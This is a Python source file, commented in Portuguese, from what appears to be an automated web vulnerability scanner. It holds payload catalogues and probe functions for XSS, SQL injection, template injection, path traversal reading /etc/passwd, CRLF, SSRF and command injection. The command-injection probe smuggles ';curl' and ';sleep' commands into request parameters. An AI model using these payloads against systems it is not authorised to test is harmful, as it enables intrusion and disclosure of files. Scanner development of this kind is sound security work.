"""Probes — as classes de injectcao do F1, cada uma com o seu testemunho.

Regra do ficheiro: nenhuma sonda devolve um achado sem o pedido que o reproduz, o que
tem de ser verdade (a agulha), o pedido irmao que tem de diferir, e o controlo que tem
de falhar. Uma sonda que nao consegue montar esses quatro elementos nao reporta nada —
fica na evidencia como 'nao mordeu'.

As classes: xss (reflexao verbatim), sqli (erro, booleano, tempo), ssti, lfi, crlf,
ssrf e cmdi (as duas ultimas com OAST).
"""
from __future__ import annotations

import hashlib
import json
import re
import secrets
import urllib.parse

from . import witness
from .contract import Candidate, Witness, write_evidence

# --- catalogos -------------------------------------------------------------

def _mark(n: int = 6) -> str:
    return secrets.token_hex(n // 2)


def xss_payloads() -> list[tuple[str, str]]:
    """(contexto, payload). O payload tem de aparecer verbatim para contar."""
    m = _mark(6)
    return [
        ("html", "<svg/onload=alert('zqx%s')>" % m),
        ("attr", "\"><svg/onload=alert('zqx%s')>" % m),
        ("js", "';alert('zqx%s');//" % m),
        ("script", "</script><svg/onload=alert('zqx%s')>" % m),
    ]


SQL_ERROR_PAYLOADS = ["'", '"', "'-- -", "')", "\\", "' OR '"]

SQL_BOOL = [
    # (true, false)
    ("' AND '1'='1", "' AND '1'='2"),
    ("1 AND 1=1", "1 AND 1=2"),
    ('" AND "1"="1', '" AND "1"="2'),
]

SQL_TIME = [
    # (payload com atraso, controlo sem atraso)
    ("'||(SELECT 1 FROM pg_sleep(5))||'", "'||(SELECT 1 FROM pg_sleep(0))||'"),
    ("' AND SLEEP(5)-- -", "' AND SLEEP(0)-- -"),
    ("';SELECT pg_sleep(5)-- -", "';SELECT pg_sleep(0)-- -"),
    ("' WAITFOR DELAY '0:0:5'-- -", "' WAITFOR DELAY '0:0:0'-- -"),
]

SSTI_PAYLOADS = [
    # (payload, agulha esperada)
    ("zqx%s{{7*7}}", "zqx%s49"),
    ("zqx%s${7*7}", "zqx%s49"),
    ("zqx%s{{7*'7'}}", "zqx%s7777777"),
    ("zqx%s<%= 7*7 %>", "zqx%s49"),
    ("zqx%s#{7*7}", "zqx%s49"),
]

LFI_PAYLOADS = [
    # (payload, agulha)
    ("../../../../../../etc/passwd", "root:x:0:0"),
    ("....//....//....//....//....//etc/passwd", "root:x:0:0"),
    ("/etc/passwd", "root:x:0:0"),
    ("php://filter/convert.base64-encode/resource=index.php", "PD9waHA"),
    ("C:\\Windows\\win.ini", "[fonts]"),
]

CRLF_PAYLOAD = "%%0d%%0aProfanus-Test: %s"


CMDI_PAYLOADS = [
    ("%s;sleep 5", "%s;sleep 0"),
    ("%s|sleep 5", "%s|sleep 0"),
    ("%s$(sleep 5)", "%s$(sleep 0)"),
]


# --- utilitarios -----------------------------------------------------------

def raw_param(url: str, name: str, value: str) -> str:
    """Como replace_param, mas com o valor LITERAL (o CRLF precisa dos %0d%0a)."""
    parts = urllib.parse.urlsplit(url)
    base = urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path, "", parts.fragment))
    q = [(k, v) for k, v in urllib.parse.parse_qsl(parts.query, keep_blank_values=True)
         if k != name]
    encoded = urllib.parse.urlencode(q)
    if encoded:
        encoded += "&"
    encoded += urllib.parse.quote(name, safe="") + "=" + urllib.parse.quote(value, safe="%:")
    sep = "?" if "?" not in base else "&"
    return base + sep + encoded + ("#" + parts.fragment if parts.fragment else "")


def _get(url: str, http, timeout: int) -> dict:
    return witness.fetch({"method": "GET", "url": url}, http, timeout)


def _w(url: str, verifier: str, expect: dict, control: dict | None = None,
       compare: dict | None = None, note: str = "") -> Witness:
    return Witness(kind="http", verifier=verifier, request={"method": "GET", "url": url},
                   expect=expect, control=control, compare=compare, samples=2, note=note)


def _bogus(url: str, value: str) -> tuple[str, str]:
    """URL com o mesmo payload num parametro que nao existe: o controlo do reflexo."""
    name = "zqxnx" + _mark(4)
    return name, witness.replace_param(url, name, value)


def _ev(ctx, name: str, data: dict) -> dict:
    return write_evidence(ctx, name, json.dumps(data, ensure_ascii=False, indent=1)[:200_000], stage="e3")


def _cand(title: str, cwe: list[str], severity: str, unit, payload: str, ev: dict,
          w: Witness, note: str = "", oast_token: str = "") -> Candidate:
    return Candidate(stage="e3", title=title, cwe=cwe, endpoint=unit.endpoint, payload=payload,
                     severity=severity, confidence="proved", reachability="proved",
                     evidence=ev, witness=w, proof="witness", oast_token=oast_token,
                     dedup_key=hashlib.sha256(title.encode()).hexdigest()[:16])


def _snap(ctx, unit, kind: str, payload: str, resp: dict, why: str = "") -> dict:
    """Guarda a resposta no run e devolve a evidencia com os dois nomes que os portoes leem."""
    from .contract import redact_text, redact_url
    tag = hashlib.sha256((unit.key() + payload).encode()).hexdigest()[:12]
    ev = _ev(ctx, "e3-%s-%s.json" % (kind, tag),
             {"url": redact_url(unit.endpoint), "param": unit.param, "payload": redact_text(payload),
              "status": resp.get("status"), "sha": resp.get("sha"), "len": resp.get("len"),
              "why": redact_text(why), "excerpt": redact_text((resp.get("text") or "")[:1500])})
    return dict(ev, response_path=ev.get("path"), evidence_path=ev.get("path"))


# --- classes ---------------------------------------------------------------

def context_at(text: str, needle: str) -> str:
    """Onde e que o marcador caiu: html | attr (dentro de aspas) | tag | script.

    Sem isto, `';alert(1)//` refletido no corpo HTML conta como XSS — e nao e. O payload
    so vale no contexto onde executa, e e isso que o teste do lab `xss-escapado` mede.
    """
    i = text.find(needle)
    if i < 0:
        return ""
    before = text[max(0, i - 300):i].lower()
    if before.rfind("<script") > before.rfind("</script>"):
        return "script"
    lt, gt = before.rfind("<"), before.rfind(">")
    if lt > gt:
        seg = before[lt:]
        if seg.count('"') % 2 or seg.count("'") % 2:
            return "attr"
        return "tag"
    return "html"


# onde cada payload vale: o contexto em que ele executa de facto
COMPAT = {"html": {"html"}, "attr": {"attr"}, "js": {"script"}, "script": {"script"}}


def probe_xss(ctx, unit, http, timeout: int) -> list[Candidate]:
    """Reflexao verbatim de um payload que quebra o contexto: a prova estatica do XSS."""
    out: list[Candidate] = []
    base = _get(unit.endpoint, http, timeout)
    csp = (base.get("headers") or {}).get("content-security-policy", "")
    for where, payload in xss_payloads()[: max(1, unit.budget)]:
        url = witness.replace_param(unit.endpoint, unit.param, payload)
        if payload in (base.get("text") or ""):
            continue
        r = _get(url, http, timeout)
        if r.get("status") == 0 or payload not in (r.get("text") or ""):
            continue
        # o payload so conta no contexto onde executa (html/attr/script), nao em qualquer sitio
        if context_at(r.get("text") or "", payload) not in COMPAT.get(where, set()):
            continue
        name, ctrl_url = _bogus(unit.endpoint, payload)
        sev = "high" if (not csp or "unsafe-inline" in csp) else "medium"
        note = "contexto " + where
        if csp and "unsafe-inline" not in csp:
            note += "; CSP presente (" + csp[:60] + ") pode bloquear a execucao"
        w = _w(url, "verbatim", {"needle": payload, "baseline_url": unit.endpoint},
               control={"request": {"method": "GET", "url": ctrl_url},
                        "expect": {"needle": payload}},
               note="XSS reflectido em " + unit.param + " (" + where + ")")
        ev = _snap(ctx, unit, "xss", payload, r, "verbatim no contexto " + where)
        out.append(_cand("XSS refletido (param %s)" % unit.param, ["CWE-79"], sev, unit,
                         payload, ev, w, note))
        break
    return out


def probe_sqli_error(ctx, unit, http, timeout: int) -> list[Candidate]:
    """Erro de SGBD estavel no corpo, ausente no valor benigno."""
    benign = "zqxbenign" + _mark(4)
    ctrl_url = witness.replace_param(unit.endpoint, unit.param, benign)
    for payload in SQL_ERROR_PAYLOADS[: max(1, unit.budget)]:
        url = witness.replace_param(unit.endpoint, unit.param, payload)
        r = _get(url, http, timeout)
        text = r.get("text") or ""
        hit = next((p for p in witness.DB_ERRORS if re.search(p, text, re.I)), "")
        if not hit:
            continue
        w = _w(url, "error_signature", {"patterns": [hit], "baseline_url": unit.endpoint},
               control={"request": {"method": "GET", "url": ctrl_url},
                        "expect": {"patterns": [hit]}},
               note="erro de SGBD por " + unit.param)
        ev = _snap(ctx, unit, "sqli", payload, r, "assinatura " + hit)
        return [_cand("SQLi por erro (param %s)" % unit.param, ["CWE-89"], "medium", unit,
                      payload, ev, w, note="assinatura: " + hit)]
    return []


def probe_sqli_bool(ctx, unit, http, timeout: int) -> list[Candidate]:
    """`true` responde como a linha de base, `false` diverge: diferenca, nao ruido."""
    base = _get(unit.endpoint, http, timeout)
    for true_p, false_p in SQL_BOOL[: max(1, unit.budget // 2)]:
        t_url = witness.replace_param(unit.endpoint, unit.param, true_p)
        f_url = witness.replace_param(unit.endpoint, unit.param, false_p)
        t = _get(t_url, http, timeout)
        if t.get("status") == 0:
            continue
        f = _get(f_url, http, timeout)
        delta = abs(t.get("len", 0) - f.get("len", 0))
        tol = max(10, int(0.02 * max(1, base.get("len", 1))))
        if delta < 20 or t.get("sha") == f.get("sha"):
            continue
        if abs(t.get("len", 0) - base.get("len", 0)) > tol:
            continue
        two_true = t_url.replace("1=1", "2=2")
        w = _w(t_url, "bool_diff", {"min_delta": 20, "tol": 0.02, "baseline_url": unit.endpoint},
               compare={"request": {"method": "GET", "url": f_url}},
               control={"request": {"method": "GET", "url": t_url},
                        "compare": {"request": {"method": "GET", "url": two_true}},
                        "expect": {"min_delta": 20, "tol": 0.02,
                                   "baseline_url": unit.endpoint}},
               note="SQLi booleana em " + unit.param)
        ev = _snap(ctx, unit, "sqli-bool", true_p + " | " + false_p, t,
                   "len true=%d false=%d base=%d" % (t.get("len", 0), f.get("len", 0), base.get("len", 0)))
        return [_cand("SQLi booleana (param %s)" % unit.param, ["CWE-89"], "medium", unit,
                      true_p + " / " + false_p, ev, w)]
    return []


def probe_sqli_time(ctx, unit, http, timeout: int) -> list[Candidate]:
    """Atraso >=4s replicado, com o mesmo payload em SLEEP(0): tempo como prova."""
    for slow, fast in SQL_TIME[:2]:
        s_url = witness.replace_param(unit.endpoint, unit.param, slow)
        f_url = witness.replace_param(unit.endpoint, unit.param, fast)
        r = _get(s_url, http, timeout)
        if float(r.get("elapsed") or 0) < 4.0:
            continue
        c = _get(f_url, http, timeout)
        if float(c.get("elapsed") or 0) > 2.5:
            continue
        w = _w(s_url, "time_delta", {"min_seconds": 4.0, "control_max": 2.5},
               compare={"request": {"method": "GET", "url": f_url}},
               control={"request": {"method": "GET", "url": f_url},
                        "expect": {"min_seconds": 4.0, "control_max": 2.5}},
               note="SQLi por tempo em " + unit.param)
        ev = _snap(ctx, unit, "sqli-time", slow, r,
                   "slow=%.2fs fast=%.2fs" % (r.get("elapsed", 0), c.get("elapsed", 0)))
        return [_cand("SQLi por tempo (param %s)" % unit.param, ["CWE-89"], "high", unit,
                      slow, ev, w)]
    return []


def probe_ssti(ctx, unit, http, timeout: int) -> list[Candidate]:
    """`zqx{{7*7}}` a devolver `zqx49`: so um motor de templates produz isso."""
    tag = _mark(4)
    for tpl, want in SSTI_PAYLOADS[: max(1, unit.budget - 1)]:
        # `.replace` e nao `%`: o payload `<%= 7*7 %>` tem `%=` e `%>`, que o operador `%` come.
        payload = tpl.replace("%s", tag)
        needle = want.replace("%s", tag)
        url = witness.replace_param(unit.endpoint, unit.param, payload)
        r = _get(url, http, timeout)
        if needle not in (r.get("text") or ""):
            continue
        _, ctrl_url = _bogus(unit.endpoint, payload)
        w = _w(url, "body_contains", {"contains": needle, "baseline_url": unit.endpoint},
               control={"request": {"method": "GET", "url": ctrl_url},
                        "expect": {"contains": needle}},
               note="SSTI em " + unit.param)
        ev = _snap(ctx, unit, "ssti", payload, r, "avaliou para " + needle)
        return [_cand("SSTI (param %s)" % unit.param, ["CWE-1336"], "high", unit, payload, ev, w)]
    return []


def probe_lfi(ctx, unit, http, timeout: int) -> list[Candidate]:
    """Traversal a devolver um ficheiro conhecido do sistema (nao reflexo: a agulha nao esta no payload)."""
    for payload, needle in LFI_PAYLOADS[: max(1, unit.budget)]:
        if needle in payload:
            continue
        url = witness.replace_param(unit.endpoint, unit.param, payload)
        r = _get(url, http, timeout)
        if needle not in (r.get("text") or ""):
            continue
        _, ctrl_url = _bogus(unit.endpoint, payload)
        w = _w(url, "body_contains", {"contains": needle, "baseline_url": unit.endpoint},
               control={"request": {"method": "GET", "url": ctrl_url},
                        "expect": {"contains": needle}},
               note="LFI em " + unit.param)
        ev = _snap(ctx, unit, "lfi", payload, r, "leu " + needle)
        return [_cand("LFI/traversal (param %s)" % unit.param, ["CWE-22"], "high", unit,
                      payload, ev, w)]
    return []


def probe_crlf(ctx, unit, http, timeout: int) -> list[Candidate]:
    """`%0d%0a` no valor cria um header novo: o `Set-Cookie` que nao era nosso."""
    tag = "zqx" + _mark(6)
    payload = CRLF_PAYLOAD % tag
    url = raw_param(unit.endpoint, unit.param, payload)
    r = _get(url, http, timeout)
    got = (r.get("headers") or {}).get("profanus-test", "")
    if tag not in got:
        return []
    ctrl_url = raw_param(unit.endpoint, unit.param, "zqxbenign")
    w = _w(url, "header_regex", {"header": "profanus-test", "regex": re.escape(tag)},
           control={"request": {"method": "GET", "url": ctrl_url},
                    "expect": {"header": "profanus-test", "regex": re.escape(tag)}},
           note="CRLF em " + unit.param)
    ev = _snap(ctx, unit, "crlf", payload, r, "header profanus-test=" + got[:40])
    return [_cand("CRLF/injecao de header (param %s)" % unit.param, ["CWE-93"], "medium", unit,
                  payload, ev, w)]


def probe_ssrf(ctx, unit, http, timeout: int, oast) -> list[Candidate]:
    """O alvo faz o pedido? O call-back com o nosso token e a unica prova admissivel."""
    if oast is None or not getattr(oast, "alive", lambda: False)():
        return []
    token = oast.token()
    target = oast.url(token)
    url = witness.replace_param(unit.endpoint, unit.param, target)
    r = _get(url, http, timeout)
    hits = oast.wait_for(token, 1, 8)
    if not hits:
        return []
    ctrl_token = oast.token()
    w = _w(url, "oast_hit", {"token": token, "wait": 12},
           control={"request": {"method": "GET", "url": unit.endpoint},
                    "expect": {"token": ctrl_token, "wait": 4}},
           note="SSRF: call-back para " + token)
    ev = _snap(ctx, unit, "ssrf", target, r,
               "call-back %s via %s de %s" % (token, hits[0].get("protocol"),
                                               hits[0].get("remote-address")))
    return [_cand("SSRF (param %s)" % unit.param, ["CWE-918"], "high", unit, target, ev, w,
                  oast_token=token)]


def probe_cmdi(ctx, unit, http, timeout: int, oast) -> list[Candidate]:
    """Comando injectado: o atraso do `sleep` ou o curl que nos bate a porta.

    OAST primeiro, e em lote: os payloads levam o MESMO token e espera-se uma vez so.
    Uma espera por payload custava 6 s em cada param de cada endpoint — o scan passava
    o tempo a olhar para um ficheiro vazio.
    """
    if oast is not None and getattr(oast, "alive", lambda: False)():
        token0 = oast.token()
        url_cb = oast.url(token0, path="/cmdi")
        tentativas: list[tuple[str, str]] = []
        for pre in (";curl -s %s", "|curl -s %s", "$(curl -s %s)"):
            payload = pre % url_cb
            u = witness.replace_param(unit.endpoint, unit.param, "zqx" + payload)
            tentativas.append((payload, u))
            _get(u, http, timeout)
        if oast.wait_for(token0, 1, 8):
            for payload, u in tentativas:
                tok = oast.token()
                alvo = u.replace(token0, tok)
                before = oast.count(tok)
                r = _get(alvo, http, timeout)
                if oast.wait_for(tok, before + 1, 6):
                    w = _w(alvo, "oast_hit", {"token": tok, "wait": 12},
                           control={"request": {"method": "GET", "url": unit.endpoint},
                                    "expect": {"token": oast.token(), "wait": 4}},
                           note="CMDi: call-back para " + tok)
                    ev = _snap(ctx, unit, "cmdi", payload, r, "call-back " + tok)
                    return [_cand("Injecao de comando (param %s)" % unit.param, ["CWE-78"],
                                  "critical", unit, payload, ev, w, oast_token=tok)]
    for slow, fast in CMDI_PAYLOADS[:2]:
        s_url = witness.replace_param(unit.endpoint, unit.param, slow % "zqx")
        f_url = witness.replace_param(unit.endpoint, unit.param, fast % "zqx")
        r = _get(s_url, http, timeout)
        if float(r.get("elapsed") or 0) < 4.0:
            continue
        c = _get(f_url, http, timeout)
        if float(c.get("elapsed") or 0) > 2.5:
            continue
        w = _w(s_url, "time_delta", {"min_seconds": 4.0, "control_max": 2.5},
               compare={"request": {"method": "GET", "url": f_url}},
               control={"request": {"method": "GET", "url": f_url},
                        "expect": {"min_seconds": 4.0, "control_max": 2.5}},
               note="CMDi por tempo em " + unit.param)
        ev = _snap(ctx, unit, "cmdi-time", slow, r, "slow=%.2fs" % r.get("elapsed", 0))
        return [_cand("Injecao de comando (param %s)" % unit.param, ["CWE-78"], "high", unit,
                      slow, ev, w)]
    return []


# (classe, funcao, precisa de OAST, pedidos tipicos por unidade)
PROBES = {
    "xss": (probe_xss, False, 3),
    "sqli_error": (probe_sqli_error, False, 4),
    "sqli_bool": (probe_sqli_bool, False, 6),
    "sqli_time": (probe_sqli_time, False, 6),
    "ssti": (probe_ssti, False, 5),
    "lfi": (probe_lfi, False, 4),
    "crlf": (probe_crlf, False, 2),
    "ssrf": (probe_ssrf, True, 2),
    "cmdi": (probe_cmdi, True, 3),
}


def run_unit(ctx, unit, http, timeout: int, oast=None) -> list[Candidate]:
    """Corre a sonda da classe da unidade. Uma excepcao nao derruba o plano."""
    entry = PROBES.get(unit.flavor or unit.cls)
    if entry is None:
        return []
    fn, needs_oast, _ = entry
    if needs_oast and (oast is None or not getattr(oast, "alive", lambda: False)()):
        return []
    try:
        if needs_oast:
            return fn(ctx, unit, http, timeout, oast)
        return fn(ctx, unit, http, timeout)
    except Exception as e:                            # noqa: BLE001
        ctx.state.setdefault("probe_errors", []).append("%s %s: %s" % (unit.cls, unit.param,
                                                                       repr(e)[:100]))
        return []
